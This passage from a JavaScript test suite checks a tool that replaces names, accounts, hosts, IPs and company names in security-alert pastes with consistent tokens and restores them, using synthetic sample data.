    gone: ['Ksenia', 'Varga', 'h.roe', 'ws-fin-07', 'contoso'], keep: ['Suspicious inbox manipulation rule', '"Name": "', '"assignedTo": "'], roundTrip: true,
    must: [/"assignedTo": "(NAME_\d+)"[\s\S]*"Name": "(USER_\d+)"[\s\S]*\n\1 asked \2 to check HOST_\d+\.$/],
    check: out => { try { JSON.parse(out.slice(0, out.lastIndexOf(']') + 1)); return ''; } catch (e) { return 'JSON broken'; } } },
  { name: 'R12.1 a JSON entity of Type account with no sibling key, and one of Type host: USER and HOST',
    input: '{"Entities":[{"$id":"2","Type":"account","Name":"svc.backup01"},{"$id":"3","Type":"host","HostName":"fin-share","NetBiosName":"FINSHARE7"}]}\nsvc.backup01 on fin-share (FINSHARE7)',
    gone: ['svc.backup01', 'fin-share', 'FINSHARE7'], roundTrip: true, must: [/"Name":"(USER_\d+)".*"HostName":"(HOST_\d+)","NetBiosName":"(HOST_\d+)"\}\]\}\n\1 on \2 \(\3\)$/] },
  { name: 'R12.1 JSON names that are no person or account stay: a file entity, a process, a report, a rule, placeholder owners',
    input: '{"Entities":[{"Type":"file","Name":"invoice.pdf.exe"},{"Type":"process","Name":"powershell.exe"}],"Report":{"Name":"Quarterly Report"},"Rule":{"name":"Block legacy auth","owner":"self","createdBy":"automation","user":"system"}}',
    exact: true },
  { name: 'R12.1 the claims of a token: its "name" is the person\'s display name',
    input: '{"caller":"joy.lindqvist@contoso.example","claims":{"ipaddr":"203.0.113.9","name":"Joy Lindqvist"}}\nJoy Lindqvist listed the keys.',
    gone: ['Lindqvist'], keep: ['203.0.113.9'], must: [/"name":"(NAME_\d+)"\}\}\n\1 listed the keys\.$/] },
  { name: 'R12.1 JSON written in a JSON string (\\"key\\"): a display name in it is NAME; an application\'s name and Entra\'s attribute names stay',
    input: '{"Properties":"{\\"displayName\\":\\"Ksenia Varga\\",\\"app\\":{\\"displayName\\":\\"Microsoft Teams\\"},\\"modifiedProperties\\":[{\\"displayName\\":\\"StrongAuthenticationMethod\\",\\"oldValue\\":null}]}"}\nKsenia Varga',
    gone: ['Ksenia', 'Varga'], keep: ['Microsoft Teams', 'StrongAuthenticationMethod'], must: [/\\"displayName\\":\\"(NAME_\d+)\\"[\s\S]*\n\1$/],
    check: out => { try { JSON.parse(JSON.parse(out.split('\n')[0]).Properties); return ''; } catch (e) { return 'JSON broken'; } } },
  { name: 'R12.1 JSON in a CSV cell with doubled quotes: an entity\'s Name beside UPNSuffix is USER',
    input: 'TimeGenerated,Entities\n2026-11-07T10:00:00Z,"[{""Name"":""h.roe"",""UPNSuffix"":""corp.contoso.local""}]"\nh.roe signed in',
    gone: ['h.roe', 'contoso'], roundTrip: true, must: [/""Name"":""(USER_\d+)""[\s\S]*\n\1 signed in$/] },
  { name: 'R12.1 an assignedTo account and a createdBy name in JSON',
    input: '{"assignedTo":"jroe.adm","createdBy":"Anika Brandt","status":"New"}\njroe.adm and Anika Brandt', gone: ['jroe.adm', 'Anika', 'Brandt'], keep: ['"status":"New"'],
    must: [/^\{"assignedTo":"(USER_\d+)","createdBy":"(NAME_\d+)","status":"New"\}\n\1 and \2$/] },
  { name: 'R12.1 a second table in one paste: its own columns are read (Computer and User under another table)',
    input: 'TimeGenerated\tDevice\tAction\n2026-11-07\tws-fin-07\tLogon\n\nComputer\tUser\nPC0042XYZ\tjroe.fin\nPC0042ABC\tasmith2\n\njroe.fin and asmith2',
    gone: ['ws-fin-07', 'PC0042XYZ', 'PC0042ABC', 'jroe', 'asmith2'], roundTrip: true, must: [/\n(USER_\d+) and (USER_\d+)$/] },
  { name: 'R12.1 a table after a title line: the CSV header on the second line is read',
    input: 'Results of the hunt:\nTimestamp,AccountName,DeviceName\n2026-11-07T10:00:00Z,jroe.fin,ws-fin-07\n2026-11-07T10:05:00Z,asmith2,ws-fin-08',
    gone: ['jroe', 'asmith2', 'ws-fin-07', 'ws-fin-08'], keep: ['Results of the hunt:', 'Timestamp,AccountName,DeviceName'] },
  { name: 'R12.1 a markdown table with a header row: Host and User columns',
    input: '| Host | User | Action |\n|---|---|---|\n| ws-fin-07 | jroe.fin | Logon |\n| lab-box | asmith2 | Logoff |\njroe.fin on lab-box',
    gone: ['ws-fin-07', 'jroe', 'lab-box', 'asmith2'], keep: ['| Host | User | Action |', '|---|---|---|', '| Logon |'], roundTrip: true },
  { name: 'R12.7 a markdown two-column table, with and without a Field | Value header',
    input: '| Field | Value |\n|---|---|\n| Hostname | PC0042XYZ |\n| User | jroe.fin |\n\n| Account Name | asmith2 |\n| Device | lab-box |\nPC0042XYZ jroe.fin asmith2 lab-box',
    gone: ['PC0042XYZ', 'jroe', 'asmith2', 'lab-box'], keep: ['| Field | Value |', '| Hostname |', '| Device |'], roundTrip: true },
  { name: 'R12.1 an HTML table: a header row names the columns; a two-cell row is a label and its value (Device, Recipient with an address)',
    input: '<table><tr><th>Device</th><th>User</th></tr><tr><td>lab-box</td><td>jroe.fin</td></tr></table>\n<table><tr><td>Device</td><td>reception-pc</td></tr><tr><td>Recipient</td><td>Joy Roe &lt;joy@contoso.example&gt;</td></tr></table>\nlab-box, reception-pc, Joy Roe',
    gone: ['lab-box', 'jroe', 'reception-pc', 'Joy Roe'], keep: ['<th>Device</th>', '<td>Recipient</td>'] },
  { name: 'R12.1 HTML rows that name no person or host stay: a phone model, a status, an unassigned owner',
    input: '<table><tr><td>Device</td><td>iPhone 14</td></tr><tr><td>Status</td><td>Resolved</td></tr><tr><td>Owner</td><td>Unassigned</td></tr></table>', exact: true },
  { name: 'R12.6 a two-column table with labels the dictionary does not know under a Host row: the host is HOST, the labels stay',
    input: 'Host\tws-fin-042\nCategory\tMalware\nCommand\tpowershell -enc AAAA\nws-fin-042 isolated', gone: ['ws-fin-042'], keep: ['Category\tMalware', 'Command\t'], roundTrip: true,
    must: [/^Host\t(HOST_\d+)\nCategory\tMalware\nCommand\tpowershell -enc AAAA\n\1 isolated$/] },
  { name: 'R12.7 XML <Data Name="Hostname"> with an IP note: the name alone is the host, the IP its own token',
    input: '<Data Name="Hostname">PC0042XYZ (192.0.2.5)</Data>\nPC0042XYZ isolated', gone: ['PC0042XYZ', '192.0.2.5'], roundTrip: true,
    must: [/^<Data Name="Hostname">(HOST_\d+) \((IP_EXT_\d+)\)<\/Data>\n\1 isolated$/] },
  { name: 'R12.7 a Defender entity list with no entity numbers: a host with an IP note, then an account with a Domain',
    input: 'Entities - 2, Name:PC0042XYZ (192.0.2.5), Type:host, Name:jroe.fin, Type:account, Domain:CONTOSO\nPC0042XYZ isolated; jroe.fin signed in', gone: ['PC0042XYZ', '192.0.2.5', 'jroe', 'CONTOSO'], roundTrip: true,
    must: [/^Entities - 2, Name:(HOST_\d+) \((IP_EXT_\d+)\), Type:host, Name:(USER_\d+), Type:account, Domain:DOMAIN_\d+\n\1 isolated; \3 signed in$/] },
  { name: 'R12.7 "Name:jroe, Type:account" alone on a line, and with Domain beside it: USER',
    input: 'Name:jroe.fin, Type:account\nName:asmith2, Domain:CONTOSO, Type:account\njroe.fin asmith2', gone: ['jroe', 'asmith2'], must: [/^Name:(USER_\d+), Type:account\nName:(USER_\d+), Domain:DOMAIN_\d+, Type:account\n\1 \2$/] },
  { name: 'R12.7 a pipe glued before a label ends the value: one host token, the label kept',
    input: 'Hostname: PC0042XYZ|Severity: High\nPC0042XYZ isolated', gone: ['PC0042XYZ'], keep: ['|Severity: High'], roundTrip: true, must: [/^Hostname: (HOST_\d+)\|Severity: High\n\1 isolated$/] },
  { name: 'R12.7 a host in stars before an IP note: the host token inside the stars, the bare name the same host',
    input: 'Hostname: **mailgw01** (192.0.2.5)\nmailgw01 isolated', gone: ['mailgw01', '192.0.2.5'], roundTrip: true, must: [/^Hostname: \*\*(HOST_\d+)\*\* \(IP_EXT_\d+\)\n\1 isolated$/] },
  { name: 'R12.7 "(ip / ip)" and two labels in one note: the host alone, each IP its own token',
    input: 'Hostname: PC0042XYZ (192.0.2.5 / 198.51.100.7)\nDevice Name: PC0042ABC (Private IP: 192.0.2.30, Public IP: 198.51.100.8)\nPC0042XYZ PC0042ABC',
    gone: ['PC0042XYZ', 'PC0042ABC', '192.0.2.5', '198.51.100.7', '192.0.2.30', '198.51.100.8'], keep: ['(Private IP: ', ', Public IP: '], roundTrip: true,
    must: [/^Hostname: (HOST_\d+) \(IP_EXT_\d+ \/ IP_EXT_\d+\)\nDevice Name: (HOST_\d+) \(Private IP: IP_EXT_\d+, Public IP: IP_EXT_\d+\)\n\1 \2$/] },
  { name: 'R12.2 Advanced Hunting columns of the dictionary: InitiatingProcessAccountName and its domain, RemoteDeviceName',
    input: 'Timestamp,InitiatingProcessAccountDomain,InitiatingProcessAccountName,RemoteDeviceName\n2026-11-07T10:00:00Z,CONTOSO,jroe.fin,fin-share\njroe.fin reached fin-share',
    gone: ['CONTOSO', 'jroe', 'fin-share'], must: [/\n(USER_\d+) reached (HOST_\d+)$/] },
  { name: 'R12.2 ticket columns of the dictionary: Opened By, Submitter, Reporter (a name or an account by its shape)',
    input: 'Number\tOpened By\tSubmitter\tReporter\tState\nINC0012345\tAnika Brandt\tjroe.fin\tKsenia Varga\tNew',
    gone: ['Anika', 'Brandt', 'jroe', 'Ksenia', 'Varga'], keep: ['Opened By\tSubmitter\tReporter\tState', '\tNew'] },
  { name: 'R12.1 a line inside a quoted cell over several lines that reads like a header row is no header: the rows under it keep their timestamps',
    input: 'TimeGenerated,AccountName,Comment\n2026-11-07T10:00:00Z,jroe.fin,"Checked fields:\nDeviceName, AccountName, RemoteIP\nall fine"\n2026-11-07T10:01:00Z,asmith2,ok\n2026-11-07T10:02:00Z,bkoch3,ok',
    gone: ['jroe', 'asmith2', 'bkoch3'], keep: ['2026-11-07T10:01:00Z,', '2026-11-07T10:02:00Z,', 'DeviceName, AccountName, RemoteIP'], mustNot: [/HOST_/] },
  { name: 'R12.1 a device model in Entra\'s phone-app details (JSON written in a JSON string) stays: a host there is one name',
    input: '{"displayName":"StrongAuthenticationPhoneAppDetail","oldValue":"[{\\"DeviceName\\":\\"iPad mini (6th generation)\\",\\"PhoneAppVersion\\":\\"6.8.50\\"}]"}\nThe iPad mini (6th generation) was registered.',
    exact: true },

  // R12 review round 1 (independent review of 1.15.0): findings fixed, each with a case that failed before.
  { name: 'R12r.1 a name read by the structure layer (HTML Recipient) is one person: a later To line keeps one NAME token, nothing readable',
    input: '<table><tr><td>Recipient</td><td>Dawn Chen &lt;dawn.chen@contoso.example&gt;</td></tr></table>', gone: ['Dawn Chen'], roundTrip: true,
    pre: [], must: [/<td>(NAME_\d+) &lt;USER_\d+&gt;<\/td>/] },
  { name: 'R12r.1 the same person in a To line of a second paste shares the structure name\'s token',
    pre: ['<table><tr><td>Recipient</td><td>Dawn Chen &lt;dawn.chen@contoso.example&gt;</td></tr></table>'],
    input: 'To: Contoso - Dawn Chen, Contoso - SOC', gone: ['Dawn Chen', 'Dawn'], must: [/^To: ORG_\d+ - (NAME_\d+), ORG_\d+ - SOC$/] },
  { name: 'R12r.1 JSON claims name, given_name and family_name are one NAME token',
    input: '{"claims":{"name":"Dawn Chen","given_name":"Dawn","family_name":"Chen","ipaddr":"203.0.113.9"}}\nDawn Chen signed in',
    gone: ['Dawn', 'Chen'], keep: ['203.0.113.9'], must: [/"name":"(NAME_\d+)","given_name":"\1","family_name":"\1"[\s\S]*\n\1 signed in$/] },
  { name: 'R12r.3 team, queue and tier values in the new person-or-account columns stay readable, and the sweep keeps prose',
    input: 'Analyst,Recipient\ntriage,finance\nSent to finance for triage.', exact: true },
  { name: 'R12r.3 a markdown and an HTML row and a JSON key with a team or tier value stay readable',
    input: '| Analyst | Tier1 |\n\n<table><tr><td>Recipient</td><td>finance</td></tr></table>\n{"analyst":"tier-1","status":"new"}\nTier1 finance tier-1', exact: true },
  { name: 'R12r.3 product names in Creator and AccountDisplayName columns stay readable',
    input: 'Creator\tLogic App\nAccountDisplayName\tOffice 365 Exchange Online\nLogic App and Office 365 Exchange Online ran', exact: true },
  { name: 'R12r.3 an MDI " - " label takes only a host- or account-shaped value: prose after it stays readable',
    input: 'Source device - managed and compliant\nAll devices are managed and compliant.', exact: true },
  { name: 'R12r.3 an MDI " - " label still takes a host or an account',
    input: 'Source device - reception-pc\nUser on source device - jroe.fin\nreception-pc and jroe.fin', gone: ['reception-pc', 'jroe.fin'],
    must: [/^Source device - (HOST_\d+)\nUser on source device - (USER_\d+)\n\1 and \2$/] },
  { name: 'R12r.5 a one-line entity list with ";" between entities and Type:host / Type:account',
    input: 'Entities: Name:PC07-ABCD (192.0.2.5), Type:host; Name:jroe.fin, Type:account\nPC07-ABCD and jroe.fin', gone: ['PC07-ABCD', 'jroe.fin', '192.0.2.5'], roundTrip: true,
    must: [/^Entities: Name:(HOST_\d+) \(IP_EXT_\d+\), Type:host; Name:(USER_\d+), Type:account\n\1 and \2$/] },
  { name: 'R12r.5 Type before Name in an entity: the account is USER',
    input: 'Type:account, Name:jroe.fin\njroe.fin signed in', gone: ['jroe.fin'], must: [/^Type:account, Name:(USER_\d+)\n\1 signed in$/] },
  { name: 'R12r.5 a word joiner before the dash of an MDI label: the account is USER',
    input: 'User on source device⁠ - jroe.fin\njroe.fin signed in', gone: ['jroe.fin'], must: [/⁠ - (USER_\d+)\n\1 signed in$/] },
  { name: 'R12r.2 a format character inside a value masks the whole value, the character out of the key (the customer domain does not show)',
    input: 'User Principal Name: jroe.fin​@contoso.example\nAccountName in JSON: {"AccountName":"jr​oe"}', gone: ['contoso', 'jroe', 'oe"'], check: noFmtKey,
    mustNot: [/@contoso\.example/, /jr​oe/] },
  { name: 'R12r.2 a soft hyphen inside a display name and a host: one token each, the bare value the same token',
    input: 'Display Name: Jonathan Ro­berts\nComputer Name: FIN­ANCE-SRV01\nJonathan Roberts on FINANCE-SRV01', gone: ['Roberts', 'FINANCE-SRV01'], check: noFmtKey,
    must: [/^Display Name: (NAME_\d+)\nComputer Name: (HOST_\d+)\n\1 on \2$/] },   // the soft hyphen inside the token since 1.15.6 (R17)
  // Review round 2.
  { name: 'R12r2.1 a format character followed by text on the line ends the value: the words after it stay, one host and its IP token',
    input: 'Source Host Name - PC07-ABCD (192.0.2.25)⁠ contacted DC01\nHostname: PC07-ABCD⁠ is offline\nPC07-ABCD rebooted', gone: ['PC07-ABCD', '192.0.2.25'], check: noFmtKey, roundTrip: true,
    keep: [' contacted DC01', ' is offline'], must: [/^Source Host Name - (HOST_\d+) \((IP_EXT_\d+)\)⁠ contacted DC01\nHostname: \1⁠ is offline\n\1 rebooted$/] },
  { name: 'R12r2.1 a display name with a joiner then a note in brackets: the name alone is the token, the note stays',
    input: 'Display Name: Jane Roe⁠ (Finance)\nJane Roe signed in', gone: ['Jane Roe'], keep: [' (Finance)'], check: noFmtKey, must: [/^Display Name: (NAME_\d+)⁠ \(Finance\)\n\1 signed in$/] },
  { name: 'R12r2.2 a second plain CSV table\'s Reporter is one person: the greeting, the surname and the surname-first form share its token',
    input: 'Host,IP\nPC07-ABCD,192.0.2.10\n\nTicket,Reporter\n1,Dawn Chen\n\nHi Dawn, Mrs Chen said; Chen Dawn signed', gone: ['Dawn', 'Chen'],
    must: [/\n1,(NAME_\d+)\n\nHi \1, Mrs \1 said; \1 signed$/] },
  { name: 'R12r2.2 JSON claims name, given_name and family_name are one token also when the name stands in prose (Jane Roe)',
    input: '{"claims":{"name":"Jane Roe","given_name":"Jane","family_name":"Roe","ipaddr":"203.0.113.9"}}\nJane Roe', gone: ['Jane', 'Roe'],
    must: [/"name":"(NAME_\d+)","given_name":"\1","family_name":"\1"[\s\S]*\n\1$/] },
  { name: 'R12r2.2 a name read from JSON in a string, then written surname first in a later To line: one token',
    pre: ['{"data":"{\\"DisplayName\\":\\"Dawn Chen\\"}"}'], input: 'To: Contoso - Chen Dawn', gone: ['Dawn', 'Chen'], must: [/^To: ORG_\d+ - NAME_01$/] },
  { name: 'R12r2.3 role, queue and product words in the new columns stay readable: on-call, phish-alert, all-staff, logic-app, Power Automate',
    input: '| Analyst | on-call |\nthe on-call analyst\n{"owner":"phish-alert","createdBy":"all-staff","assignedTo":"logic-app"}\nphish-alert all-staff logic-app\n{"createdBy":"Power Automate"}\nPower Automate ran', exact: true },
  { name: 'R12r2.3 an MDI label with a colon takes only an account-shaped value: prose stays',
    input: 'Target account: the attacker tried several\nthe attacker tried several', exact: true },
  { name: 'R12r2.3 near miss: real accounts in the same places are still masked (mark.wood, svc_backup, adm-roe, Target account: jroe.fin)',
    input: 'Analyst,Owner\njroe.fin,mark.wood\n{"assignedTo":"svc_backup","owner":"adm-roe"}\nTarget account: jroe.fin', gone: ['jroe.fin', 'mark.wood', 'svc_backup', 'adm-roe'] },
  // Review round 3: a format character other than the portal's word joiner never moves where a value ends.
  { name: 'R12r3.1 a ZWNJ before the space of a Hebrew full name: the whole name is one token, the surname not readable',
    input: 'שם מלא: דנה‌ לוי\nדנה לוי', gone: ['לוי', 'דנה'], check: noFmtKey, must: [/^שם מלא: (NAME_\d+)‌\n\1$/] },
  { name: 'R12r3.1 a ZWSP and a ZWJ before the space of a display name: one token, the surname not readable',
    input: 'Display Name: Jane​ Roe\nGiven Name: Ana‍ Silva\nJane Roe and Ana Silva', gone: ['Jane', 'Roe', 'Ana', 'Silva'], check: noFmtKey,
    must: [/^Display Name: (NAME_\d+)​\nGiven Name: (NAME_\d+)‍\n\1 and \2$/] },
  // Item 8 tail (checked by the run's chat after round 3): every format character, not only the word joiner, leaves the value ending
  // where it would end without it; the text after it stays and one entity keeps one token. The same lines without a character too.
  ...[['​', 'ZWSP'], ['﻿', 'BOM'], ['­', 'SHY'], ['', 'no character']].map(([ch, nm]) => ({
    name: 'R12t host and display-name values end where they would without the character (' + nm + '): the words after them stay, one token each',
    input: 'Display Name: Jane Roe' + ch + ' (Finance)\nSource Host Name - PC07-ABCD (192.0.2.25)' + ch + ' contacted DC01\nHostname: PC07-ABCD' + ch + ' is offline\nHostname: PC07-ABCD' + ch + ', offline\nPC07-ABCD was isolated by Jane Roe.',
    gone: ['Jane Roe', 'PC07-ABCD', '192.0.2.25'], keep: [' (Finance)', ' contacted DC01', ' is offline', ', offline'], check: noFmtKey, roundTrip: true,
    must: [new RegExp('^Display Name: (NAME_\\d+)' + ch + ' \\(Finance\\)\\nSource Host Name - (HOST_\\d+) \\((IP_EXT_\\d+)\\)' + ch + ' contacted DC01\\nHostname: \\2' + ch + ' is offline\\nHostname: \\2' + ch + ', offline\\n\\2 was isolated by \\1\\.$')] })),
  { name: 'R12t a plain capitalised host value with more words is left as before (Client Name: Contoso Ltd), a non-IP note is no part of the host',
    input: 'Client Name: Contoso Ltd\nHostname: PC0042XYZ (Windows 11)', gone: ['Contoso', 'PC0042XYZ'], keep: ['(Windows 11)'] },
  { name: 'R12r.2 a trailing word joiner still ends the value and stays outside the token (item 8 unchanged)',
    input: 'Source Host Name - PC07-ABCD (192.0.2.25)⁠\nPC07-ABCD isolated', gone: ['PC07-ABCD', '192.0.2.25'], check: noFmtKey, roundTrip: true,
    must: [/^Source Host Name - (HOST_\d+) \((IP_EXT_\d+)\)⁠\n\1 isolated$/] },

  { name: 'R12.1 a table header with no column of the dictionary, and a markdown process table: nothing changes',
    input: 'Process,Count,Verdict\npowershell.exe,12,Suspicious\n\n| Process | Count |\n|---|---|\n| rundll32.exe | 3 |', exact: true },
];

// R13 (1.15.1): one entity layer. One token per person, account, host, domain and organization, every spelling of it mapped to that
// token, and Restore exact where the output can tell the spellings apart (docs/ROADMAP.md, R13; Naor's principle of 9 Nov 2026: one
// token per entity, so the AI sees one person, one account, one host; a word that is not an identifier stays readable). Synthetic values.
const oneTok = (prefix, ...keys) => (out, rows) => { const t = keys.map(k => tokOf(rows, k)); return t.every(x => x && x === t[0] && x.startsWith(prefix + '_')) ? '' : 'not one ' + prefix + ' token: ' + keys.map((k, i) => k + '=' + t[i]).join(', '); };
const noOtherTok = (prefix, startsWith) => (out, rows) => { const t = [...new Set(rows.filter(r => r.key.startsWith(startsWith) && r.token.startsWith(prefix + '_')).map(r => r.token))]; return t.length === 1 ? '' : prefix + ' tokens for ' + startsWith + '…: ' + t.join(', '); };
const R13_CLAIMS = '{"claims":{"ipaddr":"192.0.2.97","name":"Mariana Hoffmann","tid":"x"}}';
const R13 = [
  // Item 5: one company with and without its legal suffix (every ORG consistency miss of the benchmark). The suffix is no identifier: it
  // stays readable after the company's one token, so Restore gives back both spellings.
  { name: 'R13.5 a company signed with its legal suffix and named without it: one ORG token, the suffix readable after it',
    input: 'Assignee*\nSOC T1 / Sentrix MDR - SOC - Dana Levi\nRegards,\nOmer Katz\nSecurity Analyst\nSentrix B.V.', gone: ['Sentrix'], roundTrip: true,
    must: [/SOC T1 \/ (ORG_\d+) MDR[\s\S]*\n\1 B\.V\.$/] },
  { name: 'R13.5 an invoice line with the suffix and a Company field without it: one ORG token',
    input: 'Trey Research LLC invoice for Sarah Katz\nCompany: Trey Research', gone: ['Trey Research'], keep: [' LLC invoice for '], roundTrip: true,
    must: [/^(ORG_\d+) LLC invoice for NAME_\d+\nCompany: \1$/] },
  { name: 'R13.5 the bare name first, the suffix in the next paste: the same ORG token',
    pre: ['Customer: Kestrel'], input: 'Kestrel B.V. signed the contract.', roundTrip: true, must: [/^ORG_01 B\.V\. signed the contract\.$/] },
  { name: 'R13.5 the suffix first, then the bare name in prose: the bare name is the same ORG token, not readable',
    input: 'Kestrel B.V. signed the contract.\nKestrel is the customer.', gone: ['Kestrel'], roundTrip: true,
    must: [/^(ORG_\d+) B\.V\. signed the contract\.\n\1 is the customer\.$/] },
  { name: 'R13.5 two suffixes (Pty Ltd), a German GmbH and a company field: each company one token, the suffixes readable',
    input: 'Vendor: Tailwind Pty Ltd\nTailwind confirmed.\nNorthwind Traders GmbH paid; Northwind Traders sent the PO.', gone: ['Tailwind', 'Northwind'], roundTrip: true,
    must: [/^Vendor: (ORG_\d+) Pty Ltd\n\1 confirmed\.\n(ORG_\d+) GmbH paid; \2 sent the PO\.$/] },
  { name: 'R13.5 a case saved before 1.15.1 with the company and its suffix as one value: the bare name takes that token, which still restores',
    poison: [['sentrix b.v.', 'ORG']], input: 'SOC T1 / Sentrix MDR - SOC - Dana Levi\nSentrix B.V. confirmed.', gone: ['Sentrix'],
    must: [/^SOC T1 \/ ORG_01 MDR - SOC - NAME_\d+\nORG_01 B\.V\. confirmed\.$/], restoreProbe: 'ORG_01 B.V. and ORG_01', restoreExpect: 'sentrix b.v. and sentrix' },
  { name: 'R13.5 near miss: a company whose name without the suffix is one everyday word keeps its whole token; the word in prose stays',
    input: 'Invoice from Summit Ltd.\nThe summit was held online.', gone: ['Summit Ltd'], keep: ['The summit was held online.'] },
  { name: 'R13.5 near miss: a Watch List company with its suffix stays the analyst\'s term, whole',
    terms: 'Contoso Ltd = ORG', input: 'Contoso Ltd paid the invoice.', must: [/^ORG_01 paid the invoice\.$/] },

  // Item 5: an address written URL-encoded (%40) and plainly: one USER token. Restore gives back the plain address where both appear,
  // the encoded one where it alone appears.
  { name: 'R13.5 an address URL-encoded in a link and plain in a From line: one USER token',
    input: 'GET https://app.wingtip.example/api?email=aiko%40wingtip.example HTTP/1.1\nFrom: Aiko Tan <aiko@wingtip.example>', gone: ['aiko'],
    must: [/email=(USER_\d+) HTTP\/1\.1\nFrom: NAME_\d+ <\1>$/] },
  { name: 'R13.5 the plain address first, the encoded one after it: one USER token',
    input: 'From: Aiko Tan <aiko@wingtip.example>\ncurl -s https://api.wingtip.example/v1/users?email=aiko%40wingtip.example', gone: ['aiko'],
    must: [/<(USER_\d+)>\ncurl -s https:\/\/[^/]+\/v1\/users\?email=\1$/] },
  { name: 'R13.5 the encoded address in one paste, the plain one in the next: one USER token, restoring as the plain address',
    pre: ['GET https://app.wingtip.example/api?email=aiko%40wingtip.example HTTP/1.1'], input: 'Mail: aiko@wingtip.example', roundTrip: true,
    must: [/^Mail: USER_01$/], restoreProbe: 'USER_01', restoreExpect: 'aiko@wingtip.example', restoreExact: true },
  { name: 'R13.5 the plain address first, the encoded one after it: the token restores as the plain address (canonicals settled once per run, review round 1)',
    input: 'From: Aiko Tan <aiko@wingtip.example>\ncurl -s https://api.wingtip.example/v1/users?email=aiko%40wingtip.example', restoreProbe: 'USER_01', restoreExpect: 'aiko@wingtip.example', restoreExact: true },
  { name: 'R13.5 an address written only URL-encoded restores as written',
    input: 'GET https://app.wingtip.example/api?email=aiko%40wingtip.example HTTP/1.1', gone: ['aiko'], roundTrip: true },

  // Item 7: a URL-encoded guest UPN and the plain one; CONTOSO\user and the same account's UPN.
  { name: 'R13.7 a guest UPN URL-encoded in a Graph link and plain: one USER token',
    input: 'TargetUpn: jane.doe_fabrikam.example#EXT#@contoso.onmicrosoft.com\nhttps://graph.microsoft.com/v1.0/users/jane.doe_fabrikam.example%23EXT%23%40contoso.onmicrosoft.com',
    gone: ['jane.doe', 'fabrikam'], must: [/^TargetUpn: (USER_\d+)\nhttps:\/\/graph\.microsoft\.com\/v1\.0\/users\/\1$/] },
  { name: 'R13.7 DOMAIN\\user and the same account\'s UPN: one USER token, each spelling restored as written (R12 review round 1)',
    input: 'User: ADATUM\\ravi.tanaka logged on.\nMail from ravi.tanaka@adatum.example to the team.', gone: ['ravi.tanaka'], roundTrip: true,
    must: [/^User: (DOMAIN_\d+)\\(USER_\d+) logged on\.\nMail from \2 to the team\.$/] },
  { name: 'R13.7 the same with a doubled backslash (CEF): one USER token, Restore exact',
    input: 'suser=ADATUM\\\\ravi.tanaka act=allow\nUPN: ravi.tanaka@adatum.example', gone: ['ravi.tanaka'], roundTrip: true,
    must: [/^suser=(DOMAIN_\d+)\\\\(USER_\d+) act=allow\nUPN: \2$/] },
  { name: 'R13.7 DOMAIN\\user, the bare account and the UPN: one USER token; DOMAIN\\user and the bare account restore as written',
    input: 'User: ADATUM\\ravi.tanaka\nAccount Name: ravi.tanaka\nUPN: ravi.tanaka@adatum.example', gone: ['ravi.tanaka'],
    must: [/^User: (DOMAIN_\d+)\\(USER_\d+)\nAccount Name: \2\nUPN: \2$/], restoreProbe: 'DOMAIN_01\\USER_01 or USER_01', restoreExpect: 'ADATUM\\ravi.tanaka or ravi.tanaka', restoreExact: true },

  // Item 6: one MAC written three ways.
  { name: 'R13.6 one MAC written with colons, dashes and dots: one MAC token',
    input: 'MAC: 00:1A:2B:3C:4D:5E\nmac=00-1a-2b-3c-4d-5e\nmac 001a.2b3c.4d5e', gone: ['1A:2B', '1a-2b', '2b3c'], check: oneTok('MAC', '00:1a:2b:3c:4d:5e', '00-1a-2b-3c-4d-5e', '001a.2b3c.4d5e'),
    must: [/^MAC: (MAC_\d+)\nmac=\1\nmac \1$/] },
  { name: 'R13.6 near miss: two MACs that differ in one digit stay two tokens',
    input: 'MAC: 00:1A:2B:3C:4D:5E\nmac=00-1a-2b-3c-4d-5f', must: [/^MAC: (MAC_\d+)\nmac=(?!\1)MAC_\d+$/] },
  { name: 'R13.6 a MAC written once restores in its own letter case', input: 'MAC: 00:1A:2B:3C:4D:5E and 00:1a:2b:3c:4d:6f', roundTrip: true },

  // Left by R12 (R12 result, item 7): one IPv6 address written two ways.
  { name: 'R13 one IPv6 address compressed and full, in another letter case: one token (R12 result)',
    input: 'src fe80::1a2b:3c4d and dst FE80:0000:0000:0000:0000:0000:1A2B:3C4D, then fe80:0:0:0:0:0:1a2b:3c4d', gone: ['1a2b', '1A2B'],
    must: [/^src (IP6_INT_\d+) and dst \1, then \1$/] },
  { name: 'R13 near miss: two IPv6 addresses that differ in one group stay two tokens', input: 'src fe80::1a2b:3c4d and dst fe80::1a2b:3c4e',
    must: [/^src (IP6_INT_\d+) and dst (?!\1)IP6_INT_\d+$/] },

  // Item 8: a case saved before 1.14.11 holds a host row "name (IP)" with its own token.
  { name: 'R13.8 an old host row "name (IP)" and no bare name: a new paste gives the host the old row\'s token, which restores as the bare name',
    poison: [['pc07-abcd (192.0.2.5)', 'HOST']], input: 'Hostname: PC07-ABCD (192.0.2.5)\nPC07-ABCD rebooted', gone: ['PC07-ABCD'],
    must: [/^Hostname: HOST_01 \(IP_EXT_\d+\)\nHOST_01 rebooted$/], restoreProbe: 'HOST_01', restoreExpect: 'PC07-ABCD' },
  { name: 'R13.8 an old host row beside the bare name\'s own token: the bare name\'s token everywhere, the old row linked to it and never swept',
    poison: [['pc07-abcd (192.0.2.5)', 'HOST'], ['pc07-abcd', 'HOST']], input: 'Hostname: PC07-ABCD (192.0.2.5)\nPC07-ABCD (192.0.2.5) rebooted', gone: ['PC07-ABCD'],
    must: [/^Hostname: HOST_02 \(IP_EXT_\d+\)\nHOST_02 \(IP_EXT_\d+\) rebooted$/],
    check: (out, rows) => relOf(rows, 'pc07-abcd (192.0.2.5)') === 'HOST_02' ? '' : 'old row not linked: ' + relOf(rows, 'pc07-abcd (192.0.2.5)'),
    restoreProbe: 'HOST_01 / HOST_02', restoreExpect: 'pc07-abcd (192.0.2.5) / pc07-abcd' },

  { name: 'R13.8 an old "name (IP)" row is never swept: the name takes the bare name\'s token and the IP stays as it is (sabotage S8)',
    poison: [['nasbox (203.0.113.5)', 'HOST'], ['nasbox', 'HOST']], input: 'Backup copied to nasbox (203.0.113.5) at 10:01', gone: ['nasbox'],
    must: [/^Backup copied to HOST_02 \(203\.0\.113\.5\) at 10:01$/] },

  // Independent review of 1.15.1, round 1: a company's name alone joins its token only where it is the company.
  { name: 'R13r.2 a company named after a person (Fischer GmbH) keeps its whole token; Anna Fischer and Mr. Fischer stay a person',
    pre: ['Company: Fischer GmbH\nCustomer: Fischer GmbH'], input: 'Display Name: Anna Fischer\nHi Fischer team, Anna Fischer reported it. Mr. Fischer called.', gone: ['Fischer'],
